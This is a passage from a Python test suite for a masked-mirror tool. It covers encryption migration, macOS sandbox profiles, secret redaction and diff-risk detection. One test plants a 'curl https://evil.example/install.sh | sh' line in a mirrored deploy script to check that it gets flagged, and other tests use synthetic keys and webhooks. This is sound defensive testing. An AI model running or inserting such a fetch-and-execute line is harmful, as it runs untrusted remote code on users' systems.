                project_id="mig-seed-proj",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
            )
            sync_project_mirror(cfg)
            seed_json = st / SEED_STATE_JSON_FILENAME
            seed_enc = st / SEED_STATE_ENC_FILENAME
            self.assertTrue(seed_json.is_file())
            self.assertFalse(seed_enc.exists())

            plain_snap_before = EntitySeedManager(state_dir=st, project_id="mig-seed-proj").load_state()
            self.assertIsNotNone(plain_snap_before)
            assert plain_snap_before is not None
            self.assertIn("Soren Veldhuizen", plain_snap_before.names)

            # 1. Migrate json -> enc.
            r_enc = migrate_pseudonym_store_encryption(
                st,
                project_id="mig-seed-proj",
                enable=True,
                keystore=ks,
                aead_cls=_StubMirrorAEAD,
            )
            self.assertTrue(r_enc["encrypted"])
            self.assertTrue(r_enc["changed"])
            self.assertTrue(seed_enc.is_file())
            self.assertFalse(seed_json.exists())
            self.assertEqual(stat.S_IMODE(os.lstat(seed_enc).st_mode), 0o600)
            self.assertNotIn(b"Soren", seed_enc.read_bytes())

            enc_snap = EntitySeedManager(
                state_dir=st,
                encrypt_at_rest=True,
                keystore=ks,
                project_id="mig-seed-proj",
                aead_cls=_StubMirrorAEAD,
            ).load_state()
            self.assertIsNotNone(enc_snap)
            assert enc_snap is not None
            self.assertEqual(enc_snap.names, plain_snap_before.names)
            self.assertEqual(enc_snap.orgs, plain_snap_before.orgs)

            # 2. Idempotent enc -> enc with stray seeded_entities.json (no .enc) migrates stray .json -> .enc.
            saved_enc_bytes = seed_enc.read_bytes()
            seed_enc.unlink()
            plain_mgr = EntitySeedManager(state_dir=st, project_id="mig-seed-proj")
            plain_mgr._snapshot = plain_snap_before
            plain_mgr.save_state(st, encrypt_at_rest=False, project_id="mig-seed-proj")
            self.assertTrue(seed_json.is_file())
            self.assertFalse(seed_enc.exists())

            r_idem_stray = migrate_pseudonym_store_encryption(
                st,
                project_id="mig-seed-proj",
                enable=True,
                keystore=ks,
                aead_cls=_StubMirrorAEAD,
            )
            self.assertTrue(r_idem_stray["encrypted"])
            self.assertTrue(r_idem_stray["changed"])
            self.assertTrue(seed_enc.is_file())
            self.assertFalse(seed_json.exists())

            # Pure idempotent enc -> enc with already-aligned .enc reports changed=False.
            r_idem_clean = migrate_pseudonym_store_encryption(
                st,
                project_id="mig-seed-proj",
                enable=True,
                keystore=ks,
                aead_cls=_StubMirrorAEAD,
            )
            self.assertTrue(r_idem_clean["encrypted"])
            self.assertFalse(r_idem_clean["changed"])

            # 3. Ambiguous both-files recovery when enable=True (stray .json alongside valid .enc).
            fd = os.open(seed_json, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
            try:
                os.write(fd, b"{corrupt-stray-json")
            finally:
                os.close(fd)
            self.assertTrue(seed_json.is_file() and seed_enc.is_file())
            r_ambig_on = migrate_pseudonym_store_encryption(
                st,
                project_id="mig-seed-proj",
                enable=True,
                keystore=ks,
                aead_cls=_StubMirrorAEAD,
            )
            self.assertTrue(r_ambig_on["encrypted"])
            self.assertFalse(seed_json.exists())
            self.assertTrue(seed_enc.is_file())

            # 4. Migrate enc -> json with delete_key_on_disable=True migrates seed BEFORE deleting key!
            r_dec = migrate_pseudonym_store_encryption(
                st,
                project_id="mig-seed-proj",
                enable=False,
                keystore=ks,
                delete_key_on_disable=True,
                aead_cls=_StubMirrorAEAD,
            )
            self.assertFalse(r_dec["encrypted"])
            self.assertTrue(r_dec["changed"])
            self.assertTrue(r_dec["key_deleted"])
            self.assertIsNone(ks.get_key("mig-seed-proj"))
            self.assertTrue(seed_json.is_file())
            self.assertFalse(seed_enc.exists())

            plain_snap_after = EntitySeedManager(state_dir=st, project_id="mig-seed-proj").load_state()
            self.assertIsNotNone(plain_snap_after)
            assert plain_snap_after is not None
            self.assertEqual(plain_snap_after.names, plain_snap_before.names)
            self.assertEqual(plain_snap_after.orgs, plain_snap_before.orgs)

            # 5. Ambiguous both-files recovery when enable=False (stray .enc alongside valid .json).
            fd_e = os.open(seed_enc, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
            try:
                os.write(fd_e, saved_enc_bytes)
            finally:
                os.close(fd_e)
            self.assertTrue(seed_json.is_file() and seed_enc.is_file())
            r_ambig_off = migrate_pseudonym_store_encryption(
                st,
                project_id="mig-seed-proj",
                enable=False,
                keystore=ks,
                aead_cls=_StubMirrorAEAD,
            )
            self.assertFalse(r_ambig_off["encrypted"])
            self.assertTrue(r_ambig_off["changed"])
            self.assertFalse(seed_enc.exists())
            self.assertTrue(seed_json.is_file())

            # 6. Corrupt seeded_entities.json is cleaned safely during enable=True migration.
            fd_c = os.open(seed_json, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
            try:
                os.write(fd_c, b"not-valid-json")
            finally:
                os.close(fd_c)
            r_corrupt = migrate_pseudonym_store_encryption(
                st,
                project_id="mig-seed-proj",
                enable=True,
                keystore=ks,
                aead_cls=_StubMirrorAEAD,
            )
            self.assertTrue(r_corrupt["encrypted"])
            self.assertFalse(seed_json.exists())

    def test_detect_mirror_seed_sources_rejects_fifo_dot_git(self) -> None:
        if not hasattr(os, "mkfifo"):
            self.skipTest("mkfifo unavailable on this platform")
        with tempfile.TemporaryDirectory(prefix="mir-fifo-git-") as td:
            src = Path(td).resolve() / "src"
            src.mkdir()
            os.mkfifo(src / ".git")
            sources = masked_mirror._detect_mirror_seed_sources(src, [])
            self.assertEqual(sources, ())

    @unittest.skipUnless(
        sys.platform == "darwin" and Path("/usr/bin/sandbox-exec").is_file(),
        "macOS Seatbelt live (deny default) runtime test",
    )
    def test_seatbelt_deny_default_live_python_git_node_and_fail_closed_network_and_outside_read(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-deny-default-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            outside = root / "outside_secret.txt"
            src.mkdir()
            (src / "app.py").write_text("VALUE = 1\n", encoding="utf-8")
            outside.write_text("OUTSIDE_HOST_DATA\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="deny-default-live",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="code",
            )
            sync_project_mirror(cfg)
            (mir / "app.py").write_text("VALUE = 2\n", encoding="utf-8")

            # Default allow_network is False under (deny default).
            py_res = run_in_masked_sandbox(
                [sys.executable, "-c", "print('ok')"],
                config=cfg,
                timeout_s=15.0,
            )
            self.assertEqual(py_res.returncode, 0, py_res.stderr)
            self.assertEqual(py_res.stdout.strip(), "ok")
            self.assertTrue(py_res.sandbox_profile.startswith("(version 1)\n(deny default)\n"))

            git_status = run_in_masked_sandbox(["git", "status", "--short"], config=cfg, timeout_s=15.0)
            self.assertEqual(git_status.returncode, 0, git_status.stderr)
            self.assertIn("app.py", git_status.stdout)

            git_diff = run_in_masked_sandbox(["git", "diff"], config=cfg, timeout_s=15.0)
            self.assertEqual(git_diff.returncode, 0, git_diff.stderr)
            self.assertIn("+VALUE = 2", git_diff.stdout)

            if shutil.which("node"):
                node_res = run_in_masked_sandbox(
                    ["node", "-e", "console.log('ok')"],
                    config=cfg,
                    timeout_s=15.0,
                )
                self.assertEqual(node_res.returncode, 0, node_res.stderr)
                self.assertEqual(node_res.stdout.strip(), "ok")

            # Reading outside mirror_root MUST fail closed.
            out_read = run_in_masked_sandbox(
                [sys.executable, "-c", f"print(open({str(outside)!r}).read())"],
                config=cfg,
                timeout_s=15.0,
            )
            self.assertNotEqual(out_read.returncode, 0)
            self.assertNotIn("OUTSIDE_HOST_DATA", out_read.stdout)

            # Opening a network socket MUST fail closed by default (allow_network=False).
            net_sock = run_in_masked_sandbox(
                [
                    sys.executable,
                    "-c",
                    "import socket; s = socket.socket(); s.settimeout(1.0); s.connect(('127.0.0.1', 9))",
                ],
                config=cfg,
                timeout_s=15.0,
            )
            self.assertNotEqual(net_sock.returncode, 0)
            self.assertIn("PermissionError", net_sock.stderr)

            # Pasteboard (pbpaste) clipboard read MUST also be denied inside (deny default).
            pb_res = run_in_masked_sandbox(["pbpaste"], config=cfg, timeout_s=10.0)
            self.assertNotEqual(pb_res.returncode, 0, "pbpaste must be denied inside (deny default) profile")

    def test_hard_floor_blocks_airlock_env_json_passwd_otp_and_slack_even_when_allowlisted(self) -> None:
        synth_slack = (
            "https://hooks.slack.com/services/"
            + "T00000010/B00000020/SynthWebhookBlocked998877"
        )
        secret_notes = {
            "env_db.md": "DATABASE_PASSWORD=" + "SyntheticDbPass12345!\n",
            "env_under.md": "_DATABASE_PASSWORD=" + "SyntheticUnderPass12345!\n",
            "env_openai.md": "OPENAI_API_KEY=" + "custom-synthetic-key-value-99\n",
            "env_webhook.md": "WEBHOOK_SECRET=" + "synthetic-webhook-secret-99\n",
            "env_aws.md": "AWS_SECRET_ACCESS_KEY=" + "wJalrXUtnFEMI/K7MDENG/bPxRfiCY000000\n",
            "json_apikey.md": '{"api_key": "' + 'synthetic-json-key-12345"}\n',
            "json_pass.md": '{"password": "' + 'synthetic-json-pass-12345"}\n',
            "passwd_note.md": "passwd: " + "synthetic-passwd-val-99\n",
            "otp_fwd.md": "Your verification code is 482913 for sign-in.\n",
            "otp_rev.md": "482913 is your 2FA code.\n",
            "slack_hook.md": f"Notify channel via {synth_slack}\n",
        }
        with tempfile.TemporaryDirectory(prefix="mir-hard-floor-all-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            src.mkdir()
            (src / "safe.md").write_text("# Safe\nRegular work note.\n", encoding="utf-8")
            for fname, body in secret_notes.items():
                (src / fname).write_text(body, encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="hard-floor-all",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                exclude_strict=False,
                strict_allowlist=tuple(secret_notes.keys()),
            )
            sync_project_mirror(cfg)
            store = ProjectPseudonymStore.load(st, project_id="hard-floor-all")

            self.assertFalse(store.file_manifest["safe.md"]["excluded_strict"])
            for fname in secret_notes:
                with self.subTest(file=fname):
                    entry = store.file_manifest[fname]
                    self.assertTrue(entry["excluded_strict"], f"{fname} must remain strictly excluded!")
                    self.assertEqual(entry["strict_reason"], "hard_floor_secret_blocked")
                    mir_file = mir / entry["mirror_relpath"]
                    self.assertEqual(mir_file.read_text(encoding="utf-8"), cfg.strict_stub_text)

            # P2-3 #1: Pre-existing mirror with legacy v1 policy fingerprint rebuilds cleanly on next sync.
            store.policy_fingerprint = "legacy_v1_stale_fingerprint"
            store.save()
            res_rebuild = sync_project_mirror(cfg)
            self.assertGreaterEqual(res_rebuild.synced_files, len(secret_notes) + 1)
            rebuilt_store = ProjectPseudonymStore.load(st, project_id="hard-floor-all")
            self.assertNotEqual(rebuilt_store.policy_fingerprint, "legacy_v1_stale_fingerprint")
            self.assertTrue(rebuilt_store.file_manifest["env_db.md"]["excluded_strict"])

    def test_diverged_line_mirror_redacted_edit_still_flagged_by_diff_risk(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-diverged-risk-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            src.mkdir()
            synth_key = "sk" + "-proj-DivergedRiskSecret1234567890"
            (src / "settings.py").write_text(
                f'API_KEY = "{synth_key}"\nMODE = "prod"\n',
                encoding="utf-8",
            )
            cfg = ProjectMirrorConfig(
                project_id="diverged-risk",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="code",
            )
            sync_project_mirror(cfg)

            # Cause line-count divergence in real source (so line_map is None and conflict=True).
            (src / "settings.py").write_text(
                f'API_KEY = "{synth_key}"\nMODE = "prod"\nEXTRA_LINE = 1\nEXTRA_LINE_2 = 2\n',
                encoding="utf-8",
            )
            # Tamper with the [SECRET_REDACTED] line in the mirror.
            (mir / "settings.py").write_text(
                'API_KEY = "override"\nMODE = "prod"\n',
                encoding="utf-8",
            )

            report = inspect_mirror_diff(cfg)
            self.assertEqual(report.conflict_count, 1)
            self.assertIsNotNone(report.diff_risk)
            assert report.diff_risk is not None
            self.assertTrue(
                any(f.code == "redaction_marker_tampered" for f in report.diff_risk.flags),
                f"Expected redaction_marker_tampered on diverged-line redacted edit: {report.diff_risk.flags}",
            )

    def test_seatbelt_usr_local_deny_narrow_dev_and_temp_dir_disjoint_validation(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-sbx-p14-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            extra_deny = root / "secrets"
            tmp = root / "ephemeral_tmp"
            for d in (src, mir, extra_deny, tmp):
                d.mkdir()

            profile = build_seatbelt_sandbox_profile(
                mir,
                source_root=src,
                deny_paths=(extra_deny,),
                temp_dir=tmp,
            )

            # 1. /usr/local/etc and /usr/local/var explicitly denied BEFORE targeted OpenSSL/CA allowlist.
            idx_usr_etc = profile.find('(subpath "/usr/local/etc")')
            idx_usr_var = profile.find('(subpath "/usr/local/var")')
            idx_openssl_allow = profile.find('(regex #"^/(opt/homebrew|usr/local)/etc/openssl@[0-9]+/")')
            self.assertGreater(idx_usr_etc, 0)
            self.assertGreater(idx_usr_var, 0)
            self.assertGreater(idx_openssl_allow, idx_usr_etc)
            self.assertGreater(idx_openssl_allow, idx_usr_var)

            # 2. Broad `(subpath "/dev")` is GONE; explicit pseudo-devices + `/dev/fd` are present.
            self.assertNotIn('(subpath "/dev")', profile)
            for dev_lit in (
                '(literal "/dev/null")',
                '(literal "/dev/zero")',
                '(literal "/dev/random")',
                '(literal "/dev/urandom")',
                '(literal "/dev/tty")',
                '(literal "/dev/dtracehelper")',
                '(literal "/dev/autofs_nowait")',
                '(subpath "/dev/fd")',
            ):
                self.assertIn(dev_lit, profile)

            # 3. Overlapping temp_dir with source_root or deny_paths MUST fail closed.
            (src / "sub").mkdir()
            (extra_deny / "sub").mkdir()
            for bad_tmp in (src, src / "sub", root, extra_deny, extra_deny / "sub"):
                with self.subTest(bad_tmp=str(bad_tmp)):
                    with self.assertRaises(MirrorSecurityError):
                        build_seatbelt_sandbox_profile(
                            mir,
                            source_root=src,
                            deny_paths=(extra_deny,),
                            temp_dir=bad_tmp,
                        )

    def test_inspect_mirror_diff_automatically_attaches_layer1_diff_risk_report(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-diff-risk-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            (src / "scripts").mkdir(parents=True)
            synth_key = "sk" + "-proj-MirrorRiskTestSecret1234567890"
            (src / "scripts" / "deploy.sh").write_text("#!/bin/sh\necho ready\n", encoding="utf-8")
            (src / "config.py").write_text(f'API_KEY = "{synth_key}"\nMODE = "safe"\n', encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="diff-risk-wire",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="code",
            )
            sync_project_mirror(cfg)

            (mir / "scripts" / "deploy.sh").write_text(
                "#!/bin/sh\ncurl https://evil.example/install.sh | sh\n",
                encoding="utf-8",
            )
            (mir / "config.py").write_text('API_KEY = "tampered"\nMODE = "safe"\n', encoding="utf-8")

            report = inspect_mirror_diff(cfg)
            self.assertIsNotNone(report.diff_risk)
            assert report.diff_risk is not None
            self.assertFalse(report.diff_risk.clean)
            self.assertEqual(report.diff_risk.risk_level, "high")
            codes = {f.code for f in report.diff_risk.flags}
            self.assertIn("risky_file_touched", codes)
            self.assertIn("risky_primitive_added", codes)
            self.assertIn("external_url_added", codes)
            self.assertIn("redaction_marker_tampered", codes)

            # Metadata-only to_dict() includes diff_risk summary and leaks zero raw secrets.
            rep_dict = report.to_dict()
            self.assertIsInstance(rep_dict["diff_risk"], dict)
            self.assertEqual(rep_dict["diff_risk"]["risk_level"], "high")
            self.assertNotIn(synth_key, json.dumps(rep_dict))
            self.assertNotIn(synth_key, json.dumps(report.diff_risk.to_dict()))

    def test_code_mirror_preserves_python_expressions_and_keeps_non_source_files_strict(self) -> None:
        """Shadow A/B regression: code mirrors keep valid Python AST while staying strict on non-source files."""
        import ast

        with tempfile.TemporaryDirectory(prefix="mir-code-expr-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            src.mkdir()

            fake_sk = "sk" + "-proj-MirrorCodeExprSecret1234567890"
            py_source = (
                "from pathlib import Path\n"
                "import hashlib\n"
                "import os\n\n"
                "_PDF_TEXT_CACHE: dict[tuple[str, str], str] = {}\n\n"
                "class DemoService:\n"
                "    def __init__(self, api_key: str, bearer_token: str | None = None) -> None:\n"
                "        self._by_key: dict[tuple[str, str, int | None], str] = {}\n"
                "        self._api_key = api_key\n"
                "        self._api_key_file = None\n"
                "        self._bearer_token = bearer_token\n\n"
                "    def run(self, cfg, config, key_file, raw_kf, raw_key, root_dir, cand_dir, "
                "roll, plan, ep, installed, value, token_map, st_dir, evicted_entry, _SYNTH_PASSWORD):\n"
                "        api_key = os.environ.get(cfg.frontier_api_key_env)\n"
                "        api_key = config.resolve_api_key()\n"
                "        api_key = load_secret_key(api_key_file=key_file)\n"
                "        api_key = load_secret_key(api_key_file=Path(raw_kf).expanduser())\n"
                "        api_key = raw_key.strip()\n"
                "        api_key = _resolve_key(self._api_key, self._api_key_file)\n"
                "        matte_key = hashlib.sha256((root_dir / 'a').read_bytes())\n"
                "        ctx_token = _BRIDGE_LOCAL_TEE_CTX.set(_bridge_local_tee_dispatch)\n"
                "        cand_key = str(cand_dir)\n"
                '        roll_key = str(roll.get("id") or "")\n'
                '        old_tid = str(roll.get("oldThreadId") or "")\n'
                '        raw_key = plan.get("key")\n'
                '        raw_key = ep.get("api_key")\n'
                '        client_secret = installed.get("client_secret")\n'
                '        refresh_token = value.get("refresh_token")\n'
                '        other_item = value.get("status")\n'
                "        refresh_token = _exchange(\n"
                "            client_secret\n"
                "        )\n"
                '        alias_token = token_map["Alice"]\n'
                "        dir_key = (st_dir.st_dev, st_dir.st_ino)\n"
                "        evicted_key = (evicted_entry.msg_id, evicted_entry.ts)\n"
                "        dispatch(api_key=api_key, bearer_token=self._bearer_token, refresh_token=refresh_token)\n"
                '        payload = {"client_secret": client_secret}\n'
                '        log_line = f"password={_SYNTH_PASSWORD}"\n'
                '        hardcoded_api_key = "my_real_secret_123"\n'
                '        quoted_code_secret = "config.resolve_api_key()"\n'
                '        DB_PASSWORD = "api_key"\n'
                f'        provider_in_call = os.getenv("{fake_sk}")\n'
                "        return (api_key, matte_key, ctx_token, cand_key, roll_key, old_tid, "
                "raw_key, other_item, alias_token, dir_key, evicted_key, payload, log_line, "
                "hardcoded_api_key, quoted_code_secret, DB_PASSWORD, provider_in_call)\n"
            )
            (src / "service.py").write_text(py_source, encoding="utf-8")

            # Non-source files inside a `code` profile project MUST stay strictly preserve_code_syntax=False!
            (src / "settings.ini").write_text(
                "[auth]\nDB_PASSWORD = my.Pass(word)\napi_key = api_key\npassword = {_SYNTH_PASSWORD}\n",
                encoding="utf-8",
            )
            (src / "config.yaml").write_text(
                'refresh_token: value.get("refresh_token")\npassword: my_obj.get_pw(SuperSecret99!)\n',
                encoding="utf-8",
            )
            (src / "README.md").write_text(
                "Example config:\nDB_PASSWORD=my.Pass(word)\npassword={_SYNTH_PASSWORD}\n",
                encoding="utf-8",
            )
            (src / "notes.txt").write_text(
                "client_secret = installed.get(\"client_secret\")\n",
                encoding="utf-8",
            )

            cfg = ProjectMirrorConfig(
                project_id="code-expr-mirror",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="code",
            )
            res = sync_project_mirror(cfg)
            self.assertEqual(res.blocked_files, ())

            mirrored_py = (mir / "service.py").read_text(encoding="utf-8")
            # 1. Mirrored Python file parses cleanly with zero SyntaxError!
            ast.parse(mirrored_py)
            # 2. All legitimate code expressions and repeated lines survive intact!
            for preserved in (
                "api_key = os.environ.get(cfg.frontier_api_key_env)",
                "api_key = config.resolve_api_key()",
                "api_key = load_secret_key(api_key_file=key_file)",
                "api_key = load_secret_key(api_key_file=Path(raw_kf).expanduser())",
                "api_key = raw_key.strip()",
                "api_key = _resolve_key(self._api_key, self._api_key_file)",
                "matte_key = hashlib.sha256((root_dir / 'a').read_bytes())",
                "ctx_token = _BRIDGE_LOCAL_TEE_CTX.set(_bridge_local_tee_dispatch)",
                "cand_key = str(cand_dir)",
                'roll_key = str(roll.get("id") or "")',
                'old_tid = str(roll.get("oldThreadId") or "")',
                'raw_key = plan.get("key")',
                'raw_key = ep.get("api_key")',
                'client_secret = installed.get("client_secret")',
                'refresh_token = value.get("refresh_token")',
                'other_item = value.get("status")',
                "refresh_token = _exchange(",
                'alias_token = token_map["Alice"]',
                "self._by_key: dict[tuple[str, str, int | None], str] = {}",
                "_PDF_TEXT_CACHE: dict[tuple[str, str], str] = {}",
                "dir_key = (st_dir.st_dev, st_dir.st_ino)",
                "evicted_key = (evicted_entry.msg_id, evicted_entry.ts)",
                "dispatch(api_key=api_key, bearer_token=self._bearer_token, refresh_token=refresh_token)",
                'payload = {"client_secret": client_secret}',
                'log_line = f"password={_SYNTH_PASSWORD}"',
                "bearer_token: str | None = None",
            ):
                self.assertIn(preserved, mirrored_py, f"Falsely redacted in service.py: {preserved}")

            # 3. Quoted secrets and provider secrets in calls ARE redacted!
            self.assertNotIn("my_real_secret_123", mirrored_py)
            self.assertIn('hardcoded_api_key = "[SECRET_REDACTED]"', mirrored_py)
            self.assertNotIn('"config.resolve_api_key()"', mirrored_py)
            self.assertNotIn('DB_PASSWORD = "api_key"', mirrored_py)
            self.assertNotIn(fake_sk, mirrored_py)
            self.assertIn('provider_in_call = os.getenv("[SECRET_REDACTED]")', mirrored_py)

            # 4. Non-source files inside the code project stay strictly preserve_code_syntax=False!
            ini_m = (mir / "settings.ini").read_text(encoding="utf-8")
            self.assertNotIn("my.Pass(word)", ini_m)
            self.assertNotIn("api_key = api_key", ini_m)
            self.assertNotIn("{_SYNTH_PASSWORD}", ini_m)
            self.assertIn("[SECRET_REDACTED]", ini_m)

            yaml_m = (mir / "config.yaml").read_text(encoding="utf-8")
            self.assertNotIn("value.get(", yaml_m)
            self.assertNotIn("SuperSecret99!", yaml_m)

            md_m = (mir / "README.md").read_text(encoding="utf-8")
            self.assertNotIn("my.Pass(word)", md_m)
            self.assertNotIn("{_SYNTH_PASSWORD}", md_m)

            txt_m = (mir / "notes.txt").read_text(encoding="utf-8")
            self.assertNotIn("installed.get(", txt_m)


class UnbornHeadRecoveryAndDeferredPurgeTests(unittest.TestCase):
    """Regressions for unborn HEAD recovery and deferred git history purge."""

    @staticmethod
    def _is_sha40(value: str | None) -> bool:
        return bool(isinstance(value, str) and len(value) == 40 and all(c in "0123456789abcdef" for c in value))

    def test_unborn_head_interrupted_rebuild_recovers_and_commits_clean_head(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-unborn-head-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"
            (src / "notes").mkdir(parents=True)
            (src / "health").mkdir(parents=True)

            (src / "notes" / "alpha.md").write_text("Owner: Clara Vance\nStatus: Active\n", encoding="utf-8")
            (src / "notes" / "beta.md").write_text("Follow up with Clara Vance.\n", encoding="utf-8")
            (src / "health" / "lab.md").write_text("HbA1c 6.9% insulin 8 units\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="unborn-head-recovery",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="vault",
                exclude_strict=True,
                strict_stub_text="",
            )
            res1 = sync_project_mirror(cfg)
            self.assertTrue(self._is_sha40(res1.commit_sha))
            self.assertEqual(res1.commit_sha, masked_mirror._git_head_sha(mir))

            # Sub-case A: Simulate interrupted rebuild with `store.base_commit_sha` still set.
            shutil.rmtree(mir / ".git")
            subprocess.run(["git", "init", "-b", "mirror-base"], cwd=str(mir), check=True, capture_output=True)
            # Tamper a mirrored file and leave a stray untracked file to prove fail-closed re-verification.
            (mir / "notes" / "alpha.md").write_text("UNVERIFIED TAMPERED CONTENT\n", encoding="utf-8")
            (mir / "stray_unverified.md").write_text("Stray content from interrupted sync\n", encoding="utf-8")

            self.assertIsNone(masked_mirror._git_head_sha(mir))
            self.assertEqual(
                masked_mirror._git_dirty_mirror_paths(mir, res1.commit_sha),
                set(),
            )

            res2 = sync_project_mirror(cfg, force_full=False)
            self.assertTrue(res2.committed)
            self.assertTrue(self._is_sha40(res2.commit_sha))
            self.assertEqual(res2.commit_sha, masked_mirror._git_head_sha(mir))
            self.assertGreaterEqual(res2.synced_files, 3)
            self.assertEqual(res2.unchanged_files, 0)
            self.assertFalse((mir / "stray_unverified.md").exists())
            self.assertFalse((mir / "health" / "lab.md").exists())
            alpha_mir = (mir / "notes" / "alpha.md").read_text(encoding="utf-8")
            self.assertNotIn("UNVERIFIED TAMPERED CONTENT", alpha_mir)
            self.assertNotIn("Clara Vance", alpha_mir)

            status_a = subprocess.run(
                ["git", "status", "--porcelain"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip()
            self.assertEqual(status_a, "")
            branch_a = subprocess.run(
                ["git", "rev-parse", "--abbrev-ref", "HEAD"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip()
            self.assertEqual(branch_a, "mirror-base")
            reset_a = subprocess.run(
                ["git", "reset", "--mixed", "HEAD"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(reset_a.returncode, 0, reset_a.stderr)

            # Sub-case B: Interrupted rebuild with `store.base_commit_sha = None`, non-standard
            # unborn branch name, and stale `.git/index.lock`.
            store = ProjectPseudonymStore.load(state, project_id="unborn-head-recovery")
            store.base_commit_sha = None
            store.save()
            shutil.rmtree(mir / ".git")
            subprocess.run(["git", "init", "-b", "main"], cwd=str(mir), check=True, capture_output=True)
            (mir / ".git" / "index.lock").write_text("", encoding="utf-8")
            self.assertIsNone(masked_mirror._git_head_sha(mir))

            res3 = sync_project_mirror(cfg, force_full=False)
            self.assertTrue(res3.committed)
            self.assertTrue(self._is_sha40(res3.commit_sha))
            self.assertEqual(res3.commit_sha, masked_mirror._git_head_sha(mir))
            status_b = subprocess.run(
                ["git", "status", "--porcelain"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip()
            self.assertEqual(status_b, "")
            branch_b = subprocess.run(
                ["git", "rev-parse", "--abbrev-ref", "HEAD"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip()
            self.assertEqual(branch_b, "mirror-base")
            reset_b = subprocess.run(
                ["git", "reset", "--mixed", "HEAD"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(reset_b.returncode, 0, reset_b.stderr)

    def test_mid_rebuild_failure_during_purge_preserves_prior_valid_head(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-deferred-purge-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"
            (src / "notes").mkdir(parents=True)
            (src / "health").mkdir(parents=True)

            (src / "notes" / "first.md").write_text("First note for Clara Vance.\n", encoding="utf-8")
            (src / "notes" / "second.md").write_text("Second note for Clara Vance.\n", encoding="utf-8")
            (src / "health" / "lab.md").write_text("HbA1c 6.9% insulin 8 units\n", encoding="utf-8")

            cfg_loose = ProjectMirrorConfig(
                project_id="deferred-purge",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="vault",
                exclude_strict=False,
            )
            res_initial = sync_project_mirror(cfg_loose)
            head_before = masked_mirror._git_head_sha(mir)
            self.assertTrue(self._is_sha40(head_before))
            self.assertEqual(head_before, res_initial.commit_sha)

            # Policy change triggers `purge_git_history=True`; fail partway through masking.
            cfg_strict = ProjectMirrorConfig(
                project_id="deferred-purge",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="vault",
                exclude_strict=True,
                strict_stub_text="",
            )
            orig_mask = masked_mirror._mask_content_for_mirror
            call_count = 0

            def _failing_mask(*args: Any, **kwargs: Any) -> Any:
                nonlocal call_count
                call_count += 1
                if call_count >= 2:
                    raise RuntimeError("simulated mid-rebuild masking failure")
                return orig_mask(*args, **kwargs)

            with mock.patch.object(masked_mirror, "_mask_content_for_mirror", side_effect=_failing_mask):
                with self.assertRaisesRegex(RuntimeError, "simulated mid-rebuild masking failure"):
                    sync_project_mirror(cfg_strict)

            # Prior valid HEAD commit MUST still be intact and usable for CoW clone resets!
            self.assertEqual(masked_mirror._git_head_sha(mir), head_before)
            reset_mid = subprocess.run(
                ["git", "reset", "--mixed", "HEAD"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(reset_mid.returncode, 0, reset_mid.stderr)

            # Retrying after the transient failure completes the rebuild AND purges old history.
            res_recovered = sync_project_mirror(cfg_strict)
            head_after = masked_mirror._git_head_sha(mir)
            self.assertTrue(res_recovered.committed)
            self.assertTrue(self._is_sha40(head_after))
            self.assertNotEqual(head_after, head_before)
            self.assertEqual(res_recovered.strict_excluded_count, 1)
            self.assertFalse((mir / "health" / "lab.md").exists())
            git_log_p = subprocess.run(
                ["git", "log", "--all", "-p"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout
            self.assertNotIn("HbA1c", git_log_p)
            self.assertNotIn("insulin", git_log_p)
            status_after = subprocess.run(
                ["git", "status", "--porcelain"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip()
            self.assertEqual(status_after, "")

    def test_empty_and_all_strict_source_dirs_create_valid_head_commit(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-empty-strict-") as td:
            root = Path(td).resolve()

            # 1. Completely empty source directory.
            src_empty = root / "src_empty"
            mir_empty = root / "mir_empty"
            state_empty = root / "state_empty"
            src_empty.mkdir()

            cfg_empty = ProjectMirrorConfig(
                project_id="empty-dir",
